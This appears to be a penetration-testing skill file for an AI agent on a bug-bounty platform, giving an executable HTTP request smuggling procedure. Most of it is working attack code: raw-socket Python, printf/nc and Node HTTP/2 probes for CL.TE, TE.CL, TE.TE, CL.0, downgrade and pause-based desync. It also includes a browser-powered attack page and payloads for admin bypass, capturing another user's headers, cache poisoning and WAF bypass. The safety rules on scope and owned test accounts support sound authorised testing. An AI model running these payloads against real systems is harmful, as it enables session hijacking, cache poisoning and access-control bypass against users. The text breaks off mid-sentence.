---
name: http-request-smuggling
category: vulnerabilities
aliases: ["http-request-smuggling", "request-smuggling", "cl-te", "desync", "second content-length", "smuggle past the proxy"]
description: Executable HTTP request smuggling procedure - per-variant raw byte probes for CL.TE, TE.CL, TE.TE, CL.0 and 0.CL, H2 downgrade desync, pause-based and browser-powered desync, with a mechanism table, pair matrix, decision tree, validation, false positives, chain-to-impact, evidence bar and platform handoff.
depends_on: []
---

# HTTP Request Smuggling

Two HTTP implementations disagree about where a request ends. One counts bytes, the other looks
for a chunk terminator; the difference is bytes one hop framed and the other parses as a new
request. The broken assumption is uniform: hops that speak the same protocol agree on its framing.
They do not. Every interpretation boundary is a surface: proxy to origin, CDN to origin, HTTP/2 to
HTTP/1.1, HTTP to AJP, HTTP to FastCGI, browser to edge, edge config to wire.

This file is the class catalogue and the executable probe set: mechanism table, per-variant bytes,
pair matrix, browser harness, impact probes, class-specific proof rules. The frontier framing
algebra, the response queue class and the blast-radius safety rules live in `http-desync-and-cache`;
this file cites them and does not restate them. A timeout is not a finding. The finding is a
server-side effect: a request the front end never saw, executed; another user's bytes captured; a
cache key seeded with attacker bytes; a queue whose response mapping shifted.

## Ownership boundary

| Question | Owner |
|---|---|
| Which variant exists on this pair, what bytes to send, what each answer means | this skill |
| Framing algebra frontier (TE.0, Expect abuse, trailers, offset arithmetic) | `http-desync-and-cache` Step 2 |
| Response queue poisoning as its own class | `http-desync-and-cache` Step 3 |
| Cache interplay after a desync, negative caching, stop rules | `http-desync-and-cache` Step 4 and Step 6 |
| The general one-variable differential method | `parser-differential-kit` |
| H2 internals: HPACK confusion, h2c deep dive, stream state | `http2-desync` |
| Key-versus-routing differential, authenticated cross-user read | `web-cache-deception` |
| Single-packet synchronization, connection-reuse races | `race-conditions` |
| Bare CR/LF and obs-fold as standalone header injection | `crlf-injection`, `header-injection` |

- `http-desync-and-cache` owns the method (inventory, decision tree, algebra, queue, cache, safety);
  this file owns the variant vocabulary, the exact bytes, and the impact probes after a differential.
- `parser-differential-kit` owns the abstract move: emit one variable, observe two consumers. Here
  the variable is a framing byte and both consumers are HTTP parsers.
- `web-cache-deception` owns the case where the URL, not the connection, is the differential; a
  smuggled request whose effect is a stored body hands the storage half there.
- `http2-desync` owns what happens inside HTTP/2. This file only uses HTTP/2 as a downgrade source.

## Mechanism table

| Mechanism | The assumption that breaks | What you can see | First probe |
|---|---|---|---|
| CL.TE | Both hops count the body by `Content-Length` | The chunked hop waits for a terminator the other trimmed away | Test 1 |
| TE.CL | Both hops frame the body as chunked | Inverted delay, or a prefix on the next response | Test 1 |
| TE.TE obfuscation | `Transfer-Encoding` is present or absent to both parsers | One hop drops the header; the pair collapses to CL.TE or TE.CL | Test 2 |
| CL.0 | A body on a bodyless method or early-answer path is consumed | The body bytes become the next origin request | Test 3 |
| 0.CL | The edge forwards bodies it did not count | The origin waits for bytes a client already sent | Test 3 |
| TE.0 | TE without CL implies no body to the edge | One hop emits a body where the other reads zero | desync Step 2 |
| H2.CL | H2 DATA length agrees with the translated `content-length` | The origin sees zero length and DATA bytes become a request | Test 4 |
| H2.TE | HTTP/2 cannot carry chunked framing downstream | The downgrade manufactures `TE: chunked` the origin honours | Test 4 |
| H2.0 | A translated request keeps its body for the origin to read | An early-answer endpoint leaves DATA in the connection buffer | Test 4 |
| CRLF in H2 header values | H2 header bytes are inert after translation | A header or request split exists only at the origin | Test 4 |
| Pause-based desync | Both hops time out together and agree when the body ended | One hop stops reading while the other keeps the bytes | Test 5 |
| Browser-powered CL.0 | Desync needs a raw socket the attacker controls | The victim's browser poisons its own connection pool | Test 6 |
| Bare CR in the request line | The request line is validated before the origin sees it | The origin answers an unknown method; the edge forwards the byte | Test 7 |
| Config-to-egress injection | Edge config values are escaped before they reach the wire | A hex escape in a transform rule becomes CRLF upstream | Test 7 |

## Required probes (completion gate)

| Probe | What it proves |
|---|---|
| `topology` | Two HTTP implementations on the path, identified without a dangerous byte |
| `timing` | One hop waits for bytes the other never sent, in the direction of a variant |
| `control` | The same request with consistent framing gets no delay |
| `reuse` | Bytes persist on the connection after a response |
| `effect` | A request the front end never sent is executed, or the queue shifts |
| `victim` | A bounded second-party read: one request, one extra read, then close |
| `cache` | Whether the effect survives on a shared key, and which key |
| `stop` | The stop reason recorded, with marker and endpoint named |

A row missing any probe is a respawn, not a negative.

## Discovery signals

| Signal | Where to find | Why it matters |
|---|---|---|
| Reverse proxy detected | `Server`, `Via`, `X-Forwarded-By` differ from the origin fingerprint | Two tiers means two parsers |
| Mixed HTTP versions | ALPN negotiates `h2` but the origin answers with HTTP/1.1 semantics | The downgrade translation is the surface |
| CDN plus origin | `X-Cache`, `CF-Ray`, `X-Amz-Cf-Id`, `X-Served-By` present | Pooling turns a local desync into a cross-user effect |
| Connection reuse confirmed | Two pipelined requests on one socket both get responses | Keep-alive is what makes smuggled bytes persist |
| AJP or FastCGI backend | Port 8009 open, `.jsp` or `.php`, Tomcat or PHP-FPM fingerprint | Protocol translation adds a framing disagreement |
| WAF in front | `X-WAF-*`, known WAF fingerprints | The WAF inspects the front end's reading, not the smuggled half |
| Demo or staging host | `demo.`, `staging.`, `dev.` on different infrastructure | Different proxy config, usually less hardened |
| Conflicting framing echoed | `TE: chunked` with `Content-Length`; both survive | No normalization means a desync candidate |
| HTTP/2 cleartext | `Upgrade: h2c` accepted on a plaintext port | The upgrade path bypasses TLS-only proxy rules |
| Configurable edge transforms | Cloudflare Transform Rules, CloudFront functions, EdgeWorkers | Hex or CRLF escapes in a config value reach the wire |
| Bare CR or LF forwarded | `GET\r /` returns a response, not a `400` | An RFC violation forwarded is a framing differential |
| Backend timeout differs from frontend | A partial request hangs longer on one tier | Timeout disagreement is the pause primitive |

## Server-pair matrix

The pair decides which test is worth sending first; it never decides the result.

| Frontend | Backend | Variant | Detection shape | Notes |
|---|---|---|---|---|
| Cloudflare | nginx or Apache | CL.TE, TE.TE | CL.TE timing probe | Transform Rules `concat()` hex escapes reach the upstream request as CRLF |
| AWS ALB | Apache or Tomcat | CL.TE, H2.CL | H2 `content-length: 0` plus a DATA frame | ALB downgrades H2 to H1; the mismatch survives |
| AWS CloudFront | Lighttpd or Tornado | Framing to cache poisoning | `GET\r /path` bare CR after the method | Negative caching stores the origin `501` under a legitimate URL |
| HAProxy | Gunicorn or Node | TE.CL, CL.TE | TE obfuscation ladder | HAProxy is strict on CL; the origin can be lenient on TE |
| nginx | Apache | TE.TE | `Transfer-Encoding : chunked` | nginx ignores the malformed name; Apache processes it |
| nginx | Node.js (llhttp) | CL.TE, TE.TE | Chunk extension with a bare LF | llhttp accepts the bare LF; nginx is strict |
| Apache Traffic Server | Node.js | CL.TE | Chunk extension with an embedded LF | ATS ends at LF, Node at CR |
| Apache mod_proxy_ajp | Tomcat over AJP | Protocol translation | Conflicting CL and TE in the AJP request | Binary AJP framing disagrees with text framing (CVE-2022-26377) |
| Akamai | IIS | TE.CL | `Transfer-Encoding: chunked, cow` | Akamai honours chunked; IIS falls back to CL |
| Envoy | Node.js | H2.CL, CL.0 | H2 DATA disagreeing with the length | The gateway trusts the frame; Node uses the header |
| Caddy | PHP-FPM over FastCGI | CL.TE | CL.TE plus TE obfuscation | The FastCGI translation boundary adds a disagreement |
| Google Cloud LB | Lighttpd or CherryPy | Bare CR method | `printf 'GET\r /index HTTP/1.1\r\n...'` | The LB forwards bare CR; the origin answers `501`; the CDN caches it |

## Preconditions and safety gate

| Precondition | How to confirm |
|---|---|
| Two HTTP implementations | Differing banners, a `Via` chain, different `400` bodies, or a second response to one request |
| Reuse between them | A second request on the same socket answers without a handshake |
| An unimportant endpoint and marker | A path unique to this run on a route whose failure harms nobody |
| A bounded victim plan | One request and one extra read on a second connection or test account, then close |
| Recording or a local transcript | `traffic_search` for the baseline pair; `repr()` for the raw bytes |
| Permission for connection-level effects | A program that forbids cross-user effects leaves this class at a recorded blocked verdict |

If a probe would poison a live shared key or shift a queue serving real users, do not send it; record
blocked with the reopen condition. Stop rules, the cache-buster caveat and the retention rule are in
`http-desync-and-cache` Step 6 and govern every test here.

## Probe harness

Raw HTTP/1.1 over a socket you own, one experiment per socket, explicit `\r\n`, `repr()` reads so a
trimmed byte is visible. Stdlib only.

```python
# /tmp/sm_probe.py - import from the test blocks below.
import socket, ssl, time

HOST, PORT = "target.example", 443
MARK = "obs-sm-1"           # unique per probe; a shifted response is attributed by the marker

def conn(tls=True, timeout=10.0):
    """A fresh socket per experiment. Never reuse a browser's or another test's connection."""
    s = socket.create_connection((HOST, PORT), timeout=timeout)
    if tls:
        s = ssl.create_default_context().wrap_socket(s, server_hostname=HOST)
    return s

def drain(s, wait=1.0, cap=65535):
    """Everything that arrived within wait seconds; repr() keeps CR/LF and truncation visible."""
    s.settimeout(wait)
    out = b""
    try:
        while True:
            chunk = s.recv(cap)
            if not chunk:
                break
            out += chunk
    except (socket.timeout, ssl.SSLError, OSError):
        pass
    return out

def show(tag, raw, limit=600):
    print("---", tag, "bytes=", len(raw))
    print(repr(raw[:limit]))
```

Rules that decide whether output means anything: raw sockets only, because `requests`, `urllib`,
`curl` and every browser recompute `Content-Length`, refuse a duplicate pair and drop a conflicting
`Transfer-Encoding`, so a client-side fix looks exactly like a server rejection. Never pipeline two
requests and call the second response smuggling: one request, read, then send. A response that only
arrives when you close the socket is a hop waiting for bytes (a candidate, and the partial `repr()`
is the record). Record time to first byte for every probe; a delay is the primary signal.

## Test 1: Timing differential for CL.TE and TE.CL

Timing is the safest first probe: it changes no shared state unless the desync is real, and it
answers the direction question with no unsafe bytes.

```
POST /obs-sm-1a HTTP/1.1
Host: target.example
Content-Length: 4
Transfer-Encoding: chunked
Connection: keep-alive

1
A
```

Four body bytes reach the chunked hop, which reads size `1`, the byte `A`, and waits for the CRLF
that never came. The TE.CL shape inverts the byte count: five bytes sent, six declared, so a
`Content-Length` hop holds the socket open for a sixth byte the chunked front end already counted as
next-request data.

```
POST /obs-sm-1b HTTP/1.1
Host: target.example
Content-Length: 6
Transfer-Encoding: chunked
Connection: keep-alive

0

```

```python
exec(open("/tmp/sm_probe.py").read())

def timed_probe(tag, head, body, first_wait=12.0, follow_wait=6.0):
    s = conn()
    t0 = time.monotonic()
    s.sendall(head + body)
    first = drain(s, wait=first_wait)
    print("%s first=%r after %.2fs" % (tag, first[:120], time.monotonic() - t0))
    s.sendall(("GET /%s-follow HTTP/1.1\r\nHost: %s\r\n\r\n" % (MARK, HOST)).encode())
    show(tag + " follow-up", drain(s, wait=follow_wait))
    s.close()

timed_probe("cl.te",
            ("POST /%s-a HTTP/1.1\r\nHost: %s\r\nContent-Length: 4\r\n"
             "Transfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n" % (MARK, HOST)).encode(),
            b"1\r\nA\r\n")
timed_probe("te.cl",
            ("POST /%s-c HTTP/1.1\r\nHost: %s\r\nContent-Length: 6\r\n"
             "Transfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n" % (MARK, HOST)).encode(),
            b"0\r\n\r\n")
```

```bash
T=target.example
# curl: header pass-through only (it re-frames the body, so this is not the framing test)
curl -sS -o /dev/null -D - --http1.1 "https://$T/obs-sm-1d" \
  -H 'Transfer-Encoding: chunked' -H 'Content-Length: 4' \
  --data-binary $'1\r\nA\r\n' -w 'status=%{http_code} ttfb=%{time_starttransfer}\n'

# bytes on the wire, deliberately inconsistent, then a pipelined follow-up
printf 'POST /obs-sm-1e HTTP/1.1\r\nHost: %s\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n1\r\nA\r\nGET /obs-sm-1e-follow HTTP/1.1\r\nHost: %s\r\n\r\n' "$T" "$T" | nc -w 10 "$T" 443
```

- A multi-second delay with no body, then `400` or a close: the waiting hop uses the opposite header.
  That is the direction answer.
- No delay and an immediate `400` for both: normalized pair, or a hop rejects the conflict. Not a
  pass; run Test 2 before concluding.
- A delay that grows when the body grows by one byte is a measurement, not load. Repeat it; one
  timing observation is not evidence (`given-007` establishes the proportionality discipline).
- Always send the control: the same request with `Content-Length` matching the bytes sent must answer
  promptly, otherwise the delay is unattributed.

## Test 2: TE obfuscation ladder

Both hops support chunked, but one is confused by an obfuscated header: it drops it and falls back to
`Content-Length` while the other processes it. Each row is a different parser pair.

| Ladder step | Exact header bytes | What a lenient parser does |
|---|---|---|
| Space before the colon | `Transfer-Encoding : chunked` | Ignores the malformed name; the peer sees no TE |
| Tab value separator | `Transfer-Encoding:\tchunked` | Accepts; a strict peer trims only a space |
| Duplicate with mixed case | `Transfer-Encoding: chunked` then `Transfer-encoding: x` | Takes the first, or the last, and disagrees |
| Invalid value after comma | `Transfer-Encoding: chunked, cow` | Splits on comma and keeps chunked; a peer rejects |
| Prefix | `Transfer-Encoding: xchunked` | A matcher accepts the suffix; peers reject |
| Truncated value | `Transfer-Encoding: chunk` | A prefix matcher accepts; a strict peer falls back to CL |
| Newline in the header name | `Transfer-Encoding\n: chunked` | Bare LF ends the line for one parser only |
| obs-fold continuation | `Transfer-Encoding: chunked\r\n abc` | Only line one is validated; the parser folds the rest |
| Chunk extension with bare LF | body `5 \nxx\r\n0\r\n\r\n` | One parser ends the extension at LF, the other at CR |

```python
exec(open("/tmp/sm_probe.py").read())

LADDER = [
    ("space-colon", b"Transfer-Encoding : chunked\r\n"),
    ("tab-value",   b"Transfer-Encoding:\tchunked\r\n"),
    ("case-dup",    b"Transfer-Encoding: chunked\r\nTransfer-encoding: x\r\n"),
    ("comma-cow",   b"Transfer-Encoding: chunked, cow\r\n"),
    ("prefix",      b"Transfer-Encoding: xchunked\r\n"),
    ("truncated",   b"Transfer-Encoding: chunk\r\n"),
    ("fold",        b"Transfer-Encoding: chunked\r\n abc\r\n"),
]

def ladder_row(name, te_bytes, body=b"1\r\nA\r\n", cl=b"4"):
    s = conn()
    head = (b"POST /" + MARK.encode() + b"-" + name.encode() + b" HTTP/1.1\r\nHost: "
            + HOST.encode() + b"\r\nContent-Length: " + cl + b"\r\n"
            + te_bytes + b"Connection: keep-alive\r\n\r\n")
    t0 = time.monotonic()
    s.sendall(head + body)
    print("%-12s %.2fs %r" % (name, time.monotonic() - t0, drain(s, wait=8.0)[:100]))
    s.sendall(("GET /%s-%s-follow HTTP/1.1\r\nHost: %s\r\n\r\n" % (MARK, name, HOST)).encode())
    show(name + " follow", drain(s, wait=4.0), limit=300)
    s.close()
    time.sleep(0.3)

for name, te in LADDER:
    ladder_row(name, te)
```

```bash
T=target.example
for TE in 'Transfer-Encoding : chunked' 'Transfer-Encoding:	chunked' 'Transfer-Encoding: chunked, cow' 'Transfer-Encoding: xchunked'; do
  printf '%-40s ' "$TE"
  printf 'POST /obs-sm-2 HTTP/1.1\r\nHost: %s\r\nContent-Length: 4\r\n%s\r\nConnection: close\r\n\r\n1\r\nA\r\n' "$T" "$TE" \
    | nc -w 6 "$T" 80 | head -1
done
```

The row matters only when it produces a difference between two observations of the same bytes: a
`400` on one row and a `200` on its sibling means the pair reads obfuscation differently, and Test
1's timer says which family it became. A uniform `400` across the ladder means the front end
normalizes or rejects TE conflicts; record it and go to Test 3, which needs no header conflict.

## Test 3: CL.0 and 0.CL endpoint sweep

CL.0 needs no header conflict. The back end does not read the body on some path, so the body stays in
the connection buffer and is parsed as the next request while the front end counts it normally. It is
the most productive variant on modern edges because nothing in the probe looks malformed.

```
POST /api/ping HTTP/1.1
Host: target.example
Content-Length: 50
Connection: keep-alive

GET /obs-sm-3-probe HTTP/1.1
Host: target.example

```

The origin answers the ping before reading 50 bytes and those bytes prefix the next request. Common
on health and status paths, favicon and static files, redirect handlers, `OPTIONS` handlers, and GETs
a proxy upgrades to POST. 0.CL is the inverse: the edge forwards a body it did not count (chunked with
no `Content-Length`, or `Content-Length: 0` with data) and the origin waits for bytes the next request
will supply.

```python
exec(open("/tmp/sm_probe.py").read())

INNER = (b"GET /" + MARK.encode() + b"-inner HTTP/1.1\r\nHost: " + HOST.encode()
         + b"\r\nX-Obs: 1\r\n\r\n")
CANDIDATES = ["/", "/api/ping", "/api/health", "/healthz", "/status", "/favicon.ico",
              "/robots.txt", "/static/app.css", "/api/version", "/redirect"]

def cl0(path):
    head = (("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Length: %d\r\n"
             "Connection: keep-alive\r\n\r\n") % (path, HOST, len(INNER))).encode()
    s = conn()
    s.sendall(head + INNER)
    first = drain(s, wait=4.0)
    s.sendall(("GET /%s-after HTTP/1.1\r\nHost: %s\r\n\r\n" % (MARK, HOST)).encode())
    print("%-18s first=%r next=%r" % (path, first[:24], drain(s, wait=4.0)[:160]))
    s.close()
    time.sleep(0.2)

for p in CANDIDATES:
    cl0(p)
```

```bash
T=target.example
printf 'POST /api/ping HTTP/1.1\r\nHost: %s\r\nContent-Length: 50\r\nConnection: keep-alive\r\n\r\nGET /obs-sm-3-probe HTTP/1.1\r\nHost: %s\r\n\r\n' "$T" "$T" | nc -w 8 "$T" 80
```

The signal is a response naming `/obs-sm-3-inner` or `/obs-sm-3-probe` that no client asked for in that
slot. A `200` on every candidate with normal follow-ups means the bodies are consumed: the variant is
absent on those paths, not on the host. Sweep the same list under `api.`, `static.` and the mobile
host before writing a pass, since endpoints differ per service.

## Test 4: HTTP/2 downgrade desync

The client speaks HTTP/2 and the origin speaks HTTP/1.1. The DATA frame defines the body; the
downgrade writes text. Where they disagree the origin parses DATA bytes as a request. HPACK-level
disagreement inside HTTP/2 belongs to `http2-desync`; the downgrade pair belongs here.

```
H2.CL:  :method POST, :path /obs-sm-4a, content-length: 0
        DATA frame: GET /obs-sm-4-probe HTTP/1.1\r\nHost: target.example\r\n\r\n
H2.TE:  :method POST, :path /obs-sm-4b, transfer-encoding: chunked
        DATA frame: 0\r\n\r\nGET /obs-sm-4-probe HTTP/1.1\r\nHost: target.example\r\n\r\n
H2.0:   :method POST, :path /api/status
        DATA frame: GET /obs-sm-4-probe HTTP/1.1\r\nHost: target.example\r\n\r\n
CRLF:   :method GET, :path /obs-sm-4d, x-obs: value\r\nTransfer-Encoding: chunked
```

H2.TE exists because the HTTP/2 spec forbids `transfer-encoding` but some front ends pass it through
in the downgrade. CRLF in a value exists because H2 binary framing permits bytes HTTP/1.1 treats as
separators.

```javascript
// /tmp/sm_h2.js - node /tmp/sm_h2.js target.example /obs-sm-4a
// A compliant client will not let DATA disagree with content-length, so write the frame yourself.
const http2 = require("http2");
const [host, path] = process.argv.slice(2);
const s = http2.connect("https://" + host);
const r = s.request({":method": "POST", ":path": path, "content-length": "0"});
r.write("GET /obs-sm-4-probe HTTP/1.1\r\nHost: " + host + "\r\n\r\n");
r.end();
r.on("response", (h) => console.log("status", h[":status"]));
r.on("data", (d) => process.stdout.write(d));
r.on("end", () => s.close());
```

```bash
# h2c cleartext upgrade probe: 101 means the upgrade path exists on the plaintext port
T=target.example
printf 'GET /obs-sm-4e HTTP/1.1\r\nHost: %s\r\nConnection: Upgrade, HTTP2-Settings\r\nUpgrade: h2c\r\nHTTP2-Settings: AAMAAABkAAQAAP__\r\n\r\n' "$T" | nc -w 6 "$T" 80 | head -8
```

The origin's answer must contain evidence of the inner request: a status line for `/obs-sm-4-probe`, a
log line, a redirect naming it. A `400` during the downgrade means the pair validated the
pseudo-headers; try LF in a value, a lowercase name, or a second DATA frame before concluding. Confirm
from the edge side too: the same request over HTTP/1.1 must not produce the inner response, or the
request was simply forwarded.

## Test 5: Pause-based desync

No header manipulation: the hops disagree about how long to wait. The front end keeps the connection
alive after the back end gave up, so bytes sent after the timeout are pipelined onto a new origin
connection.

1. Send a partial request: `POST / HTTP/1.1`, `Content-Length: 100`, 50 bytes, then pause.
2. The origin times out, closes parser state, or replies `408`; the edge still holds the client socket.
3. Send the remaining 50 bytes plus the smuggled request on the same socket.
4. If the edge forwards the trailing bytes to a fresh origin connection, the inner request runs.

```python
exec(open("/tmp/sm_probe.py").read())

PAUSE = 30.0     # must exceed the origin timeout, not the edge timeout
s = conn(timeout=PAUSE + 20)
s.sendall(("POST /%s-pause HTTP/1.1\r\nHost: %s\r\nContent-Length: 100\r\n"
           "Connection: keep-alive\r\n\r\n" % (MARK, HOST)).encode() + b"A" * 50)
print("half sent, pausing %.0fs" % PAUSE)
time.sleep(PAUSE)
s.sendall(b"A" * 50 + (b"GET /" + MARK.encode() + b"-inner HTTP/1.1\r\nHost: "
                       + HOST.encode() + b"\r\n\r\n"))
show("after resume", drain(s, wait=8.0))
s.sendall(("GET /%s-after HTTP/1.1\r\nHost: %s\r\n\r\n" % (MARK, HOST)).encode())
show("follow-up", drain(s, wait=6.0))
s.close()
```

```bash
T=target.example
{ printf 'POST /obs-sm-5 HTTP/1.1\r\nHost: %s\r\nContent-Length: 100\r\nConnection: keep-alive\r\n\r\n' "$T"
  printf 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA'
  sleep 30
  printf 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAGET /obs-sm-5-inner HTTP/1.1\r\nHost: %s\r\n\r\n' "$T"
  sleep 5; } | nc -w 15 "$T" 80
```

This works where CL.TE does not, because both hops agree on header parsing. It is vulnerable when the
edge timeout exceeds the origin timeout and the edge keeps the client connection alive after the
origin closed. A `408` followed by a normal response is a candidate; the proof is that step 4's inner
request is executed, or that the next response is the previous request's response. Safety: a pause
holds an origin worker and looks like slow-loris to monitoring, so bound the pause, one per endpoint,
and record it.

## Test 6: Browser-powered desync

When CL.0 exists, a browser can trigger it: the victim's HTTP/1.1 pool is shared across same-origin
requests, so bytes the origin did not consume poison the victim's own later requests, with no client
tooling on their side.

```html
<!-- attacker page: trigger the server-side desync from the victim's browser -->
<script>
fetch("https://target.example/api/ping", {
  method: "POST",
  body: "GET /obs-sm-6-poisoned HTTP/1.1\r\nHost: target.example\r\n\r\n",
  mode: "no-cors",
  credentials: "include"
});
// the victim's next same-origin request on that pooled connection can receive the
// response to the smuggled request instead of its own
</script>
```

```python
# prove the server half first; a browser will not show you the connection state
exec(open("/tmp/sm_probe.py").read())
body = b"GET /obs-sm-6-poisoned HTTP/1.1\r\nHost: " + HOST.encode() + b"\r\n\r\n"
s = conn()
s.sendall((("POST /api/ping HTTP/1.1\r\nHost: %s\r\nContent-Length: %d\r\n"
            "Connection: keep-alive\r\n\r\n") % (HOST, len(body))).encode() + body)
print("res1", repr(drain(s, wait=4.0)[:120]))
s.sendall(("GET /obs-sm-6-after HTTP/1.1\r\nHost: %s\r\n\r\n" % HOST).encode())
print("res2", repr(drain(s, wait=4.0)[:300]))
s.close()
```

Three requirements: the target accepts a cross-origin `no-cors` POST, the browser reuses the
connection for a later same-origin request, and a server-side CL.0 exists. Delivery is a page on a host
you control and a victim session you own: `browser_session` `action="open"`, `action="navigate"` to
that page, `action="checkpoint"` and `action="screenshot"`. Browser harness behavior is
`browser-session`'s; this file only owns the server half that makes the client half possible.

## Test 7: Impact probes

A differential is a lead. Each probe converts it into an impact claim; each is safe to send once.

**Access control bypass.** Smuggle a request the front end would never authorize:

```
POST /obs-sm-7a HTTP/1.1
Host: target.example
Content-Length: 128
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target.example
X-Forwarded-For: 127.0.0.1
```

The inner request rides the front end's already-authorized connection and reaches the origin without
the edge's IP or header check. Confirmation is the origin's admin response for a request you did not
send, or a `302` to an admin path. If the origin still enforces its own check, the bypass is routing
only: say so, and use `vendor-021`'s routing-shadow model, in which the same backend is often
reachable through a less restricted rule.

**Credential capture.** Leave a request body open so the next user's headers land inside it:

```
POST /obs-sm-7b HTTP/1.1
Host: target.example
Content-Length: 220
Transfer-Encoding: chunked

0

POST /obs-sm-7c HTTP/1.1
Host: target.example
Content-Length: 500
Content-Type: application/x-www-form-urlencoded
Connection: keep-alive

search=
```

The next request's headers become part of `search`. Bound the read to one victim request and one
extra read, then close, and never retain another user's session material. Two accounts you own are
enough to prove the mechanism.

**Cache seed.** Smuggle a request that makes the origin produce attacker content under a cacheable key,
then fetch that key without the poison. Key choice, buster caveat and the cross-user read are
`http-desync-and-cache` Step 4 and `cache-poisoning`; the smuggling half is the inner request's path,
which is the key.

**WAF bypass.** Put the blocked payload in the smuggled request's body, not the carrier: the edge
never parses it as a request and the origin does.

**Negative caching and bare CR.** `GET\r /path HTTP/1.1` reaches some origins as an unknown method and
answers `501`; if a CDN stores that under the clean URL, legitimate traffic gets an error. Confirm the
byte was forwarded: an origin `501` in place of the edge's `400`. Even without negative caching, the
response-queue effect survives.

**Config-to-egress.** For edge config that reaches the upstream request, test hex escapes (`\x0d\x0a`),
unicode escapes and raw newlines in every configurable string field. The test is a pair: escaped value
produces no header at the origin, raw value produces a header the edge logs never show.

## Decision tree

```
two requests, one variable, same socket
|-- one hop holds the socket open
|   |-- decided by CL against bytes that reached the chunked hop -> CL.TE (Test 1)
|   |-- inverted: the CL hop waits for a byte the chunked hop kept -> TE.CL (Test 1)
|   +-- no framing conflict; the pause itself caused it -> pause-based (Test 5)
|-- no timing difference
|   |-- an obfuscated TE changes one hop's body length -> TE.TE ladder (Test 2)
|   |-- a body on an early-answer path becomes a request -> CL.0 (Test 3)
|   |-- the edge forwards a body the origin did not count -> 0.CL (Test 3)
|   |-- client speaks h2, origin answers h1.1 semantics -> downgrade (Test 4)
|   |-- TE with no CL changes body behaviour per method -> TE.0 (hand to http-desync-and-cache)
|   +-- nothing differs -> record the pair as normalized and leave the class
|-- a response arrives that no request of yours asked for
|   |-- it names your marker -> real effect; a queue or cache question
|   |-- it names another user's path -> stop, retain nothing, record the window
|   +-- it is your own pipelined request -> client artifact, not smuggling
|-- only a browser can deliver the trigger
|   +-- server-side CL.0 confirmed -> browser-powered desync (Test 6)
+-- edge config values reach the wire
    +-- hex or CRLF escapes survive -> config-to-egress (Test 7)
```

## Validation

1. Differential pair: framing request plus its consistent control, same host and socket, one variable,
   byte for byte, with time to first byte for both.
2. Parser-pair identity: two implementations named by fingerprint (banner, `400` body shape, header
   order, `501` text), not by assumption.
3. Server-side effect: the inner request executed, evidenced by a response naming its path, a log line,
   or a state change only that request could cause.
4. Victim proof: a bounded second-party read that does not reproduce for the control connection, with
   marker and ordering recorded.
5. Reversibility: the effect stops when reuse is disabled or the framing pair is consistent, which is
   what rules out a cache or proxy answering on its own.
6. Cache effect, when claimed: a clean fetch of the key without your bytes returns the poisoned body
   inside the TTL.

## False positives

- Single-tier architecture: one parser cannot disagree with itself.
- No connection reuse between tiers: each request gets a new origin connection.
- Both tiers run the same parser and version: the differential does not exist.
- A library fixed the framing. `requests`, `urllib`, `axios`, `curl` and browsers recompute
  `Content-Length` and refuse a conflicting pair; a clean `400` may be the client, not the target.
- Pipelining mistaken for smuggling: two requests getting two responses is normal.
- A proxy in front of you re-framed the request, so the origin never saw your bytes.
- A WAF or CDN error page that looks like an origin response: the edge's fingerprint, not the origin's.
- HTTP/2 end to end with no downgrade: no HTTP/1.1 bytes exist to smuggle.
- A timeout on a slow endpoint mistaken for a desync delay; the control must be fast.
- A malformed probe answered `400` by every layer: a normalized pair, not a vulnerability.
- A response that changed because of a cache HIT from an earlier test, not the probe just sent.
- Another user's content that is actually shared content; compare two accounts you own before claiming
  a queue effect.
- A bare CR probe answered `501` by the edge, not because the origin forwarded the byte.

## Chain to impact

| Chain | Steps | What lifts the severity |
|---|---|---|
| Smuggling to cache poisoning | Inner request's response is stored under a public key | Every visitor of that key gets attacker bytes |
| Smuggling to credential capture | A partial request appends the next user's headers to a stored parameter | Mass session hijack, one capture per connection |
| Smuggling to authentication bypass | Inner `GET /admin` rides the pooled connection | Admin functionality without the edge's check |
| Smuggling to WAF bypass | SQLi or XSS in the smuggled body | A blocked class becomes exploitable |
| Smuggling to queue effects | The response mapping shifts off by one | Another user's response reaches you: `http-desync-and-cache` Step 3 owns the class |
| Smuggling to web cache deception | Seed a victim-targeted URL into the cache | Private body under a public key: `web-cache-deception` owns the read |
| Smuggling to request hijacking | A prefix rewrites the next request's path or host | Persistent redirect for everyone pooled |
| Smuggling to account takeover | Capture a session, then persist a poisoned login page | Mass account takeover |

Desync yields request routing and queue effects, response-queue poisoning, credential capture and
cache effects; it does not route to an internal network by `Host`. For SSRF to metadata, prove the
SSRF primitive with `ssrf` and use `cloud-credential-path` for the metadata walk.

## Evidence bar

| Artefact | What it must show | Source |
|---|---|---|
| Differential pair | Same request, one variable, two behaviours, byte for byte | `repr()` transcript; `traffic_get` when the request crossed the proxy |
| Parser-pair identity | Two fingerprints, or one hop answering with the other's error shape | Clean and malformed response headers and bodies |
| Server-side effect | The inner request ran or the queue shifted | The bounded victim step |
| Victim-impact proof | Who got which response or cached object, plus a control that does not reproduce it | Second socket, test account, clean fetch |
| Transcript | Raw request and response bytes with timestamps and the marker | Local transcript; `traffic_blob` for a proxied large body |

Rejected as evidence: a delay on its own; a `400`, `417`, `501` or `505`; two responses when your
client sent two requests; a marker in your own response; a `MISS`; an error repeating after a
malformed probe; anything that disappears when reuse is disabled.

The raw socket transcript is local because those bytes never crossed the proxy: say so, attach the
`repr()` output with timestamps, and bind the proxy-visible baseline pair with `bind_finding_traffic`.
A fabricated traffic id is worse than no binding.

## Platform execution path

1. `chain-building` with `vulnclass="http-request-smuggling"` for the chain skeleton and proof bar.
2. `program_intel` with `action="scope"` to confirm every host and port is in scope and the class is
   payable; `action="detail"` when severity is contested.
3. `traffic_search` with `host` and `body_contains` (a framing header, the marker, an origin error
   string) for the request that already reached the parser; `traffic_get` with the row `id`; then
   `traffic_blob` with the `hash` when a body was truncated. Raw socket bytes are not in the store.
4. `obsidra_test_account` with `action="plan"` then `action="register"` when a victim identity is
   needed; `action="reveal"` for the credential. Only accounts you own are victim material.
5. `browser_session` `action="open"`, `action="navigate"` to the attacker page for the browser
